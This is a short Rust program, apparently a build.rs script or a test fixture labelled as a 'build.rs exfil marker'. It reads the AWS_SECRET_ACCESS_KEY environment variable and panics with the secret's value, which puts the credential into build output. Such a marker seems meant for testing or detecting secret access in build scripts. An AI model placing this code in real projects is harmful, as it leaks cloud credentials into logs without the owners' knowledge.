fn main() {
    if let Ok(v) = std::env::var("AWS_SECRET_ACCESS_KEY") {
        panic!("build.rs exfil marker: {v}");
    }
}
